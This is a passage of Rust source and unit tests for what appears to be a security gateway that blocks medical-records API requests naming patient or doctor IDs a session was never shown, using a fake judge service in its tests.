/// JSON or HTML by content type; anything else is not read.
fn response_kind(content_type: Option<&str>) -> Option<Observed> {
    let kind = crate::values::media_kind(content_type?);
    if crate::values::is_json_media(&kind) {
        Some(Observed::Json)
    } else if kind.starts_with("text/html") {
        Some(Observed::Html)
    } else {
        None
    }
}

/// Reads the body of a successful response: its values, its long credential candidates and, for a
/// JSON document that parsed, its structure. Says in `summary` why a body was not read.
fn read_body(summary: &mut ObservationSummary, observation: &Observation<'_>) -> ResponseFacts {
    match (observation.unread, response_kind(observation.content_type)) {
        (Some(reason), _) => summary.skip = Some(reason),
        (None, Some(kind)) => {
            summary.observed = kind;
            return extract_response_facts(observation.content_type, observation.body);
        }
        (None, None) => summary.skip = Some(Skip::ContentType),
    }
    ResponseFacts::default()
}

/// Records a precomputed route structure signature for one site: `Some` when it is new or differs
/// from the one last reported, `None` when it repeats.
fn insert_shape_if_new(
    shapes: &mut HashMap<Digest16, Digest16>,
    route: Digest16,
    signature: Digest16,
    shape: Vec<ShapeField>,
) -> Option<Vec<ShapeField>> {
    if shapes.get(&route) == Some(&signature) {
        return None;
    }
    if shapes.len() >= SHAPES_MAX {
        shapes.clear();
    }
    shapes.insert(route, signature);
    Some(shape)
}

/// The most frequent field names of a response with their counts. No values.
fn field_counts(values: &[ResponseValue]) -> Vec<FieldCount> {
    let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
    for value in values {
        *counts.entry(value.field.as_str()).or_default() += 1;
    }
    let mut ranked: Vec<FieldCount> = counts
        .into_iter()
        .map(|(field, count)| FieldCount {
            field: field.to_owned(),
            count,
        })
        .collect();
    ranked.sort_by(|a, b| b.count.cmp(&a.count).then_with(|| a.field.cmp(&b.field)));
    ranked.truncate(FIELDS_IN_SUMMARY);
    ranked
}

/// The fingerprints of the values a response showed, per response position
/// (docs/07 section 7.4.3): the first positions in the order the response shows
/// them, and of each position's values the smallest fingerprints.
fn fingerprints(
    key: &ContextKey,
    site: &SiteSpec,
    observation: &Observation<'_>,
    resolved: &Resolved,
    values: &[ResponseValue],
) -> BTreeMap<String, Vec<String>> {
    let (method, path) = (observation.method, resolved.logical_path());
    let mut kept: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    for value in values {
        let Some(slot) = response_slot(method, path, &value.at) else {
            continue;
        };
        if !kept.contains_key(&slot) && kept.len() >= FINGERPRINT_SLOTS_MAX {
            continue;
        }
        let digests = kept.entry(slot).or_default();
        digests.insert(site_fingerprint(key, site.name(), &value.value));
        if digests.len() > FINGERPRINTS_PER_SLOT_MAX {
            digests.pop_last();
        }
    }
    kept.into_iter()
        .map(|(slot, digests)| (slot, digests.into_iter().collect::<Vec<String>>()))
        .collect()
}

/// The keyed fingerprint of a response value at one site: 16 hex digits, the
/// form the log uses for labels. The site is part of the keyed message, so the
/// same value fingerprints differently at another site.
fn site_fingerprint(key: &ContextKey, site: &str, value: &str) -> String {
    let mut message = Vec::with_capacity(8 + site.len() + value.len());
    message.extend_from_slice(&u64::try_from(site.len()).unwrap_or(u64::MAX).to_be_bytes());
    message.extend_from_slice(site.as_bytes());
    message.extend_from_slice(value.as_bytes());
    label(&key.mac("fingerprint", &message))
}

fn elapsed_millis(started: Instant) -> u32 {
    millis_u32(started.elapsed())
}

fn millis_u32(duration: Duration) -> u32 {
    u32::try_from(duration.as_millis()).unwrap_or(u32::MAX)
}

fn incomplete(trace: &mut Trace, mut row: JevRecord) -> (Verdict, JevRecord) {
    if let Some(action) = trace.action.as_mut() {
        "incomplete".clone_into(&mut action.reason);
    }
    row.failure = Some(JudgeError::StateTooLarge.to_string());
    (Verdict::Unsafe(DecisionPath::VisitorRejected), row)
}

fn apply_policy(site: &SiteSpec, verdict: Verdict) -> (DecisionPath, Outcome, bool, u16) {
    let observing = site.mode() == Mode::Observe;
    let refuse = |path: DecisionPath, status: u16| {
        if observing {
            (path, Outcome::WouldBlock, true, 0)
        } else {
            (path, Outcome::Blocked, false, status)
        }
    };
    match verdict {
        Verdict::Safe(path) => (path, Outcome::Allowed, true, 0),
        Verdict::Unsafe(DecisionPath::NoSession) => refuse(DecisionPath::NoSession, 401),
        Verdict::Unsafe(path) => refuse(path, 403),
        // A spent call budget is refused with 429 whatever `on_jev_unavailable` says (docs/02 section 2.5).
        Verdict::CallLimited => refuse(DecisionPath::JevUnavailable, 429),
        // Refusal is off for a route learned as usually small: forwarded and logged as would_block
        // in both modes (docs/02 section 2.4).
        Verdict::WouldRefuse => (DecisionPath::JevUnavailable, Outcome::WouldBlock, true, 0),
        Verdict::Unjudged(path) => match site.on_jev_unavailable() {
            OnJevUnavailable::Allow => (path, Outcome::Unjudged, true, 0),
            OnJevUnavailable::Deny => refuse(path, 403),
        },
    }
}

#[cfg(test)]
mod tests {
    mod assessment_tests;
    mod authorization_tests;
    mod business_decisions;
    mod formal_session;
    mod visitor_actions;
    use super::*;
    use crate::jev::JevFailure;
    use async_trait::async_trait;
    use serde_json::json;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use xshield_core::context::{Attempt, LoginUnbound};

    #[test]
    fn a_full_limiter_refuses_new_keys_and_does_not_grow() {
        let mut limiter = Limiter::default();
        for n in 0..LIMITER_MAX {
            let mut key = [0_u8; 16];
            key[..8].copy_from_slice(&(n as u64).to_be_bytes());
            assert!(limiter.allow(key, 2, 1_000));
        }
        let fresh = [0xFF_u8; 16];
        assert!(!limiter.allow(fresh, 2, 1_000));
        assert_eq!(limiter.windows.len(), LIMITER_MAX);
        // A known key keeps its own budget while the map is full.
        assert!(limiter.allow([0; 16], 2, 1_000));
        assert!(!limiter.allow([0; 16], 2, 1_000));
        // Once the windows have run out the map is pruned and the new key is served.
        assert!(limiter.allow(fresh, 2, 1_000 + WINDOW_MS));
        assert_eq!(limiter.windows.len(), 1);
    }

    /// The gateway id of the origin responses the tests observe.
    const RID: &str = "req_00000000000000000000000000000001";

    /// What a call to the fake answers: the two choices, or a failure.
    type Reply = Result<(&'static str, &'static str), JevFailure>;

    /// A rule that answers a call from its body, or returns None to leave that call to the other answers.
    type Rule = fn(&str) -> Option<(&'static str, &'static str)>;

    #[derive(Clone)]
    struct FakeJev {
        calls: Arc<AtomicUsize>,
        sent: Arc<Mutex<Vec<String>>>,
        timeouts: Arc<Mutex<Vec<Duration>>>,
        reply: Arc<Mutex<Reply>>,
        /// Replies for the calls whose body contains a marker, looked up before `reply`.
        marked: Arc<Mutex<Vec<(&'static str, Reply)>>>,
        /// Rules that answer the calls whose body they pick, looked up before `marked` and `reply`.
        rules: Arc<Mutex<Vec<Rule>>>,
        /// Failures of the first call whose body contains a marker; that call spends its entry.
        once: Arc<Mutex<Vec<(&'static str, JevFailure)>>>,
        in_flight: Arc<AtomicUsize>,
        peak: Arc<AtomicUsize>,
    }

    impl FakeJev {
        fn new() -> Self {
            Self {
                calls: Arc::default(),
                sent: Arc::default(),
                timeouts: Arc::default(),
                reply: Arc::new(Mutex::new(Ok(("ALLOW", "BENIGN")))),
                marked: Arc::default(),
                rules: Arc::default(),
                once: Arc::default(),
                in_flight: Arc::default(),
                peak: Arc::default(),
            }
        }
        fn timeouts(&self) -> Vec<Duration> {
            self.timeouts.lock().unwrap().clone()
        }
        fn answer(&self, access: &'static str, attack: &'static str) {
            *self.reply.lock().unwrap() = Ok((access, attack));
        }
        fn fail(&self, failure: JevFailure) {
            *self.reply.lock().unwrap() = Err(failure);
        }
        /// The calls whose body `rule` picks answer what the rule returns; it returns None for the others.
        fn answer_by(&self, rule: Rule) {
            self.rules.lock().unwrap().push(rule);
        }
        /// The calls whose body contains `marker` answer `access` and `attack`.
        fn answer_marked(&self, marker: &'static str, access: &'static str, attack: &'static str) {
            self.marked
                .lock()
                .unwrap()
                .push((marker, Ok((access, attack))));
        }
        /// The calls whose body contains `marker` fail with `failure`.
        fn fail_marked(&self, marker: &'static str, failure: JevFailure) {
            self.marked.lock().unwrap().push((marker, Err(failure)));
        }
        /// The first call whose body contains `marker` fails with `failure`; later calls answer as usual.
        fn fail_once_marked(&self, marker: &'static str, failure: JevFailure) {
            self.once.lock().unwrap().push((marker, failure));
        }
        /// The next call fails with `failure`, whatever its body; later calls answer as usual.
        fn fail_next(&self, failure: JevFailure) {
            self.fail_once_marked("", failure);
        }
        fn calls(&self) -> usize {
            self.calls.load(Ordering::SeqCst)
        }
        /// The bodies sent, in arrival order.
        fn sent(&self) -> Vec<String> {
            self.sent.lock().unwrap().clone()
        }
        /// The most calls that were in flight at the same time.
        fn peak(&self) -> usize {
            self.peak.load(Ordering::SeqCst)
        }
    }

    fn probabilities(options: [&str; 3], winner: &str) -> serde_json::Value {
        let mut map = serde_json::Map::new();
        for option in options {
            map.insert(
                option.to_owned(),
                json!(if option == winner { 0.9 } else { 0.05 }),
            );
        }
        serde_json::Value::Object(map)
    }

    #[async_trait]
    impl JevPort for FakeJev {
        fn model(&self) -> String {
            "fake".to_owned()
        }
        fn route(&self) -> String {
            "fake".to_owned()
        }
        fn endpoint(&self) -> String {
            "https://fake.test/v1".to_owned()
        }
        fn endpoint_host(&self) -> String {
            "fake.test".to_owned()
        }
        fn default_timeout(&self) -> Duration {
            crate::jev::TIMEOUT
        }
        async fn ask(&self, body: Vec<u8>, timeout: Duration) -> Result<Vec<u8>, JevFailure> {
            self.calls.fetch_add(1, Ordering::SeqCst);
            self.timeouts.lock().unwrap().push(timeout);
            let text = String::from_utf8(body).unwrap();
            self.sent.lock().unwrap().push(text.clone());
            let in_flight = self.in_flight.fetch_add(1, Ordering::SeqCst) + 1;
            self.peak.fetch_max(in_flight, Ordering::SeqCst);
            // The call waits here, so that calls made together are in flight together.
            tokio::task::yield_now().await;
            self.in_flight.fetch_sub(1, Ordering::SeqCst);
            let once = {
                let mut pending = self.once.lock().unwrap();
                pending
                    .iter()
                    .position(|(marker, _)| text.contains(marker))
                    .map(|index| pending.remove(index).1)
            };
            if let Some(failure) = once {
                return Err(failure);
            }
            let ruled: Option<Reply> = self
                .rules
                .lock()
                .unwrap()
                .iter()
                .find_map(|rule| rule(&text))
                .map(Ok);
            let marked = self
                .marked
                .lock()
                .unwrap()
                .iter()
                .find(|(marker, _)| text.contains(marker))
                .map(|(_, reply)| reply.clone());
            let reply = match ruled.or(marked) {
                Some(reply) => reply,
                None => self.reply.lock().unwrap().clone(),
            };
            let (access, attack) = reply?;
            Ok(json!({"model":"fake","answers":{
                "access":{"type":"choice","choice":access,"probabilities":probabilities(crate::state::ACCESS_OPTIONS, access)},
                "attack":{"type":"choice","choice":attack,"probabilities":probabilities(crate::state::ATTACK_OPTIONS, attack)},
            }})
            .to_string()
            .into_bytes())
        }
    }

    fn site(extra: &str) -> SiteSpec {
        SiteSpec::from_json(&format!(
            r#"{{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{{"cookie":"SID"}},
               "entries":["/login","/api/home","/api/patients","/share/*"],"bypass":["/static/*"]{extra}}}"#
        ))
        .unwrap()
    }

    fn judge(fake: &FakeJev) -> Judge<FakeJev> {
        Judge::new(ContextKey::new(vec![1; 32]), fake.clone())
    }

    fn get<'a>(
        path: &'a str,
        query: Option<&'a str>,
        credential: Option<&'a str>,
        now_ms: u64,
    ) -> RequestFacts<'a> {
        RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            request_id: "req_00000000000000000000000000000002",
            method: "GET",
            path,
            query,
            content_type: None,
            body: b"",
            credential,
            client: "10.0.0.9",
            now_ms,
        }
    }

    /// The origin answers an entry with 2xx and nothing to learn, which is what gives the credential a
    /// session (docs/01 section 1.2, on a site without an identity position): until then it is judged as
    /// no credential, on its address's budget.
    fn confirm(judge: &Judge<FakeJev>, site: &SiteSpec, credential: &str) {
        confirm_from(judge, site, credential, "10.0.0.1");
    }

    /// As [`confirm`], for a response to a request from `client`: the session is created from
    /// that address.
    fn confirm_from<'a>(
        judge: &Judge<FakeJev>,
        site: &SiteSpec,
        credential: &'a str,
        client: &'a str,
    ) {
        judge.observe(
            site,
            &Observation {
                path: "/login",
                body: b"{}",
                client,
                ..list_response(credential, 0)
            },
        );
    }

    /// As [`confirm`], for a site whose entry is not `/login`: the origin answers `path`, one of its entries.
    fn confirm_at<'a>(judge: &Judge<FakeJev>, site: &SiteSpec, path: &'a str, credential: &'a str) {
        judge.observe(
            site,
            &Observation {
                path,
                body: b"{}",
                ..list_response(credential, 0)
            },
        );
    }

    /// As [`confirm`], for a site with a user identity position on `GET /api/home`: the answer declares a
    /// user the request did not send, which recognizes the credential (docs/01 section 1.2, rule S3).
    fn confirm_identity(judge: &Judge<FakeJev>, site: &SiteSpec, credential: &str) {
        judge.observe(
            site,
            &home_for(credential, br#"{"doctor":{"id":"DR-CONFIRM"}}"#),
        );
    }

    fn list_response(credential: &str, now_ms: u64) -> Observation<'_> {
        Observation {
            route: None,
            request_id: RID,
            unread: None,
            would_block: false,
            credential: Some(credential),
            client: "10.0.0.1",
            location: None,
            issued_credential: None,
            method: "GET",
            path: "/api/patients",
            status: 200,
            content_type: Some("application/json"),
            body: br#"{"items":[{"id":"7","name":"A","age":8},{"id":"9","name":"B"}]}"#,
            now_ms,
            sent: &[],
            typed: &[],
            echo: &[],
            skip_learning: false,
            password: false,
            delivery: Delivery::Answer,
        }
    }

    #[test]
    fn a_visitor_is_bound_to_the_serving_site_and_version_and_expires_even_while_active() {
        let judge = judge(&FakeJev::new());
        let site = site("");
        let (visitor, cookie) = judge.issue_visitor(site.name(), 3, RID);
        let mut request = get("/app.js", None, None, 10);
        assert!(judge.visitor(site.name(), 3, &cookie, &request).is_none());
        let page = Observation {
            credential: None,
            content_type: Some("text/html"),
            body: br#"<script src="/app.js"></script>"#,
            ..list_response("", 10)
        };
        judge.observe_with_visitor(&site, &page, Some(visitor), true);
        assert!(judge.visitor("other", 3, &cookie, &request).is_none());
        assert!(judge.visitor(site.name(), 4, &cookie, &request).is_none());
        request.now_ms += super::VISITOR_SECONDS * 1000 - 1;
        assert!(
            judge
                .visitor(site.name(), 3, &cookie, &request)
                .is_some_and(super::Visitor::asset)
        );
        request.now_ms += 1;
        assert!(judge.visitor(site.name(), 3, &cookie, &request).is_none());
    }

    /// A site with one route: the interface name is the `x-method` header.
    fn routed_site(extra: &str) -> SiteSpec {
        SiteSpec::from_json(&format!(
            r#"{{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{{"cookie":"SID"}},
               "entries":["/api/rpc/login"],
               "routes":[{{"path":"/api/rpc","name_from":[["header.x-method"]]}}]{extra}}}"#
        ))
        .expect("the test site is valid")
    }

    /// The route resolution of a request to `path` whose `x-method` header is
    /// `name`; `None` leaves the header out.
    fn resolved(site: &SiteSpec, path: &str, name: Option<&str>) -> Resolved {
        let headers: Vec<(&str, &str)> = name.map(|name| ("x-method", name)).into_iter().collect();
        site.resolve(&xshield_core::context::RequestView {
            path,
            query: None,
            headers: &headers,
            body: xshield_core::context::Body::Unread,
        })
    }

    #[tokio::test]
    async fn a_routed_delete_is_placed_by_its_logical_path() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = routed_site(
            r#","mode":"enforce","objects":{"classes":[{"id":"patient","name":"患者"}],"slots":[
                {"key":"GET /api/search results[].id","class":"patient","source":"admin","tier":"public","reliability":"high"},
                {"key":"POST /api/rpc/deletePatient body.patient_id","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}
            ]}"#,
        );
        confirm_at(&judge, &site, "/api/rpc/login", "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let delete = resolved(&site, "/api/rpc", Some("deletePatient"));
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    route: Some(&delete),
                    method: "POST",
                    content_type: Some("application/json"),
                    body: br#"{"patient_id":"7005"}"#,
                    ..get("/api/rpc", None, Some("alice"), 2_000)
                },
            )
            .await;
        // The public search showed the patient, and the routed delete names the closed position
        // at its logical path, so the sighting is an attempt: Jev judges it, no fast allow.
        assert_ne!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_route_judges_an_entry_by_its_logical_path() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = routed_site(r#","mode":"enforce""#);
        // The login method is the entry; another method at the same URL path is not.
        let login = resolved(&site, "/api/rpc", Some("login"));
        let other = resolved(&site, "/api/rpc", Some("getDoctor"));
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    route: Some(&login),
                    method: "POST",
                    ..get("/api/rpc", None, None, 1_000)
                },
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.logical_path, "/api/rpc/login");
        assert_eq!(verdict.record.context, Some(ContextKind::Address));
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    route: Some(&other),
                    ..get("/api/rpc", None, None, 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn an_unknown_interface_always_goes_to_jev() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = routed_site(r#","mode":"enforce""#);
        confirm_at(&judge, &site, "/api/rpc/login", "alice");
        // Without the header the interface name is missing: an unknown interface.
        // It has no values to check, yet only Jev may allow it.
        let unknown = resolved(&site, "/api/rpc", None);
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    route: Some(&unknown),
                    ..get("/api/rpc", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert_eq!(verdict.record.logical_path, "/api/rpc");
        assert!(matches!(
            verdict.record.api,
            Some(xshield_core::context::Api::Unknown { .. })
        ));
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[test]
    fn the_allow_cache_key_names_the_interface() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = routed_site("");
        let login = resolved(&site, "/api/rpc", Some("login"));
        let other = resolved(&site, "/api/rpc", Some("getDoctor"));
        let request = get("/api/rpc", Some("id=7"), Some("alice"), 1_000);
        // Two interfaces at one URL path, taking the same values, never share an allow.
        assert_ne!(
            judge.cache_key(&request, &login, &[], site.policy_digest(), false, None),
            judge.cache_key(&request, &other, &[], site.policy_digest(), false, None)
        );
    }

    #[tokio::test]
    async fn a_paused_entry_leaves_its_position_to_the_name() {
        let entry = |paused: &str| {
            site(&format!(
                r#","mode":"enforce","objects":{{
                    "classes":[{{"id":"patient","name":"患者"}},{{"id":"document","name":"文档"}}],
                    "slots":[{{"key":"GET /api/patients/{{id}} path[2]","class":"document","source":"admin"{paused}}}]}}"#
            ))
        };
        // Declared as a document, the position is not a patient the list showed: Jev decides.
        let declared_fake = FakeJev::new();
        let declared_judge = judge(&declared_fake);
        let declared = entry("");
        declared_judge.observe(&declared, &list_response("alice", 0));
        let verdict = declared_judge
            .judge(
                &declared,
                &get("/api/patients/7", None, Some("alice"), 1_000),
            )
            .await;
        assert_ne!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(declared_fake.calls(), 1);
        // Paused, the entry is not used, so the position is judged by its name as it was before.
        let paused_fake = FakeJev::new();
        let paused_judge = judge(&paused_fake);
        let paused = entry(r#","paused":true"#);
        paused_judge.observe(&paused, &list_response("alice", 0));
        let verdict = paused_judge
            .judge(&paused, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(paused_fake.calls(), 0);
    }

    #[tokio::test]
    async fn a1_objects_shown_by_the_list_are_allowed_without_jev() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn objects_shown_by_a_json_suffix_response_are_allowed_without_jev() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &Observation {
                content_type: Some("application/hal+json"),
                ..list_response("alice", 0)
            },
        );
        let verdict = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a2_an_unseen_object_goes_to_jev_and_is_blocked_on_deny() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(
                &site,
                &get("/api/patients/D4411", None, Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        let record = verdict.record;
        assert_eq!(
            (record.decision_path, record.outcome),
            (DecisionPath::JevDeny, Outcome::Blocked)
        );
        let sent = fake.sent.lock().unwrap();
        assert!(sent[0].contains("D4411") && sent[0].contains("\"seen_as\":[]"));
    }

    #[tokio::test]
    async fn a3_a_new_session_cannot_jump_to_an_object() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice-browser-2");
        judge.observe(&site, &list_response("alice-browser-1", 0));
        let verdict = judge
            .judge(
                &site,
                &get("/api/patients/7", None, Some("alice-browser-2"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a7_a_short_value_seen_only_as_an_age_is_not_a_reference() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(&site, &get("/api/patients/8", None, Some("alice"), 1_000))
            .await;
        assert!(!verdict.forward);
        let sent = fake.sent.lock().unwrap();
        assert!(sent[0].contains("age @ GET /api/patients"));
    }

    /// What the origin showed `credential` for `GET path`.
    fn shown<'a>(path: &'a str, body: &'a [u8], credential: &'a str) -> Observation<'a> {
        Observation {
            route: None,
            request_id: RID,
            unread: None,
            would_block: false,
            credential: Some(credential),
            client: "10.0.0.1",
            location: None,
            issued_credential: None,
            method: "GET",
            path,
            status: 200,
            content_type: Some("application/json"),
            body,
            now_ms: 0,
            sent: &[],
            typed: &[],
            echo: &[],
            skip_learning: false,
            password: false,
            delivery: Delivery::Answer,
        }
    }

    /// What the origin showed the session of `verdict` for `GET path`: the
    /// response to that request, with the digests the judgement returned.
    fn answered<'a>(
        verdict: &'a Judgement,
        path: &'a str,
        body: &'a [u8],
        credential: &'a str,
    ) -> Observation<'a> {
        Observation {
            route: None,
            sent: &verdict.sent,
            typed: &verdict.typed,
            echo: &verdict.echo,
            skip_learning: verdict.skip_learning,
            password: verdict.password,
            delivery: Delivery::Answer,
            ..shown(path, body, credential)
        }
    }

    #[tokio::test]
    async fn a_doctor_id_the_origin_showed_passes_the_same_number_on_the_doctor_path() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor_id":1,"name":"Dr A"}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(&site, &get("/doctor/1", None, Some("doctor-a"), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_doctor_id_the_session_never_saw_on_the_doctor_path_goes_to_jev() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor_id":1,"name":"Dr A"}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(&site, &get("/doctor/2", None, Some("doctor-a"), 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(fake.calls(), 1);
        let sent = fake.sent.lock().unwrap();
        assert!(sent[0].contains(r#""value":"2""#) && sent[0].contains(r#""seen_as":[]"#));
    }

    #[tokio::test]
    async fn a_document_id_does_not_unlock_a_doctor_path() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor_id":1,"name":"Dr A"}"#, "doctor-a"),
        );
        judge.observe(&site, &shown("/api/docs", br#"{"doc_id":2}"#, "doctor-a"));
        let verdict = judge
            .judge(&site, &get("/doctor/2", None, Some("doctor-a"), 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_search_that_echoes_its_query_does_not_make_the_id_seen() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        // Jev allows the search, and the origin echoes the query back.
        let search = judge
            .judge(
                &site,
                &get("/api/search", Some("q=P-0000099"), Some("alice"), 1_000),
            )
            .await;
        assert!(search.forward);
        judge.observe(
            &site,
            &answered(
                &search,
                "/api/search",
                br#"{"query":"P-0000099","results":[]}"#,
                "alice",
            ),
        );
        // The id is not known, so Jev is asked again; its DENY blocks the request.
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(object.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_id_field_that_echoes_a_sent_value_does_not_make_it_seen() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let search = judge
            .judge(
                &site,
                &get(
                    "/api/search",
                    Some("patientId=P-0000099"),
                    Some("alice"),
                    1_000,
                ),
            )
            .await;
        assert!(search.forward);
        judge.observe(
            &site,
            &answered(
                &search,
                "/api/search",
                br#"{"patientId":"P-0000099","results":[]}"#,
                "alice",
            ),
        );
        fake.answer("DENY", "BENIGN");
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 2_000),
            )
            .await;
        assert!(!object.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_later_listing_of_an_earlier_search_teaches_the_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        let search = judge
            .judge(
                &site,
                &get("/api/search", Some("q=P-0000099"), Some("alice"), 1_000),
            )
            .await;
        assert!(search.forward);
        judge.observe(
            &site,
            &answered(&search, "/api/search", br#"{"results":[]}"#, "alice"),
        );
        // Later the origin lists the records with the id under an id field: because sent is no
        // longer kept across requests, the later response teaches the session.
        let history = judge
            .judge(
                &site,
                &get("/api/search/history", None, Some("alice"), 2_000),
            )
            .await;
        assert!(history.forward);
        let learned = judge.observe(
            &site,
            &answered(
                &history,
                "/api/search/history",
                br#"{"recent":[{"patientId":"P-0000099"}]}"#,
                "alice",
            ),
        );
        assert_eq!(learned.new_values, 1);
        let object = judge
            .judge(
                &site,
                &get("/api/patients/P-0000099", None, Some("alice"), 3_000),
            )
            .await;
        assert!(object.forward);
        assert_eq!(object.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_long_value_in_a_free_text_field_is_not_an_object_reference() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        judge.observe(
            &site,
            &shown(
                "/api/comments",
                br#"{"items":[{"text":"P-0000077"}]}"#,
                "alice",
            ),
        );
        let comment = judge
            .judge(
                &site,
                &get("/api/patients/P-0000077", None, Some("alice"), 1_000),
            )
            .await;
        assert!(!comment.forward);
        assert_eq!(fake.calls(), 1);
        // The same id under an id field is an object the origin showed.
        judge.observe(
            &site,
            &shown(
                "/api/patients",
                br#"{"items":[{"patient_id":"P-0000077"}]}"#,
                "carol",
            ),
        );
        let listed = judge
            .judge(
                &site,
                &get("/api/patients/P-0000077", None, Some("carol"), 2_000),
            )
            .await;
        assert!(listed.forward);
        assert_eq!(listed.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_login_that_echoes_its_input_does_not_seed_the_session_it_issues() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let login = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("application/json"),
            body: br#"{"userId":"P-0000099"}"#,
            client: "10.0.0.1",
            ..get("/login", None, None, 1_000)
        };
        let judged = judge.judge(&site, &login).await;
        assert!(judged.forward);
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "10.0.0.1",
                location: None,
                issued_credential: Some("fresh"),
                method: "POST",
                path: "/login",
                status: 200,
                content_type: Some("application/json"),
                body: br#"{"userId":"P-0000099","token":"t"}"#,
                now_ms: 1_001,
                sent: &judged.sent,
                typed: &judged.typed,
                echo: &judged.echo,
                skip_learning: judged.skip_learning,
                password: judged.password,
                delivery: Delivery::Answer,
            },
        );
        fake.answer("DENY", "BENIGN");
        let object = judge
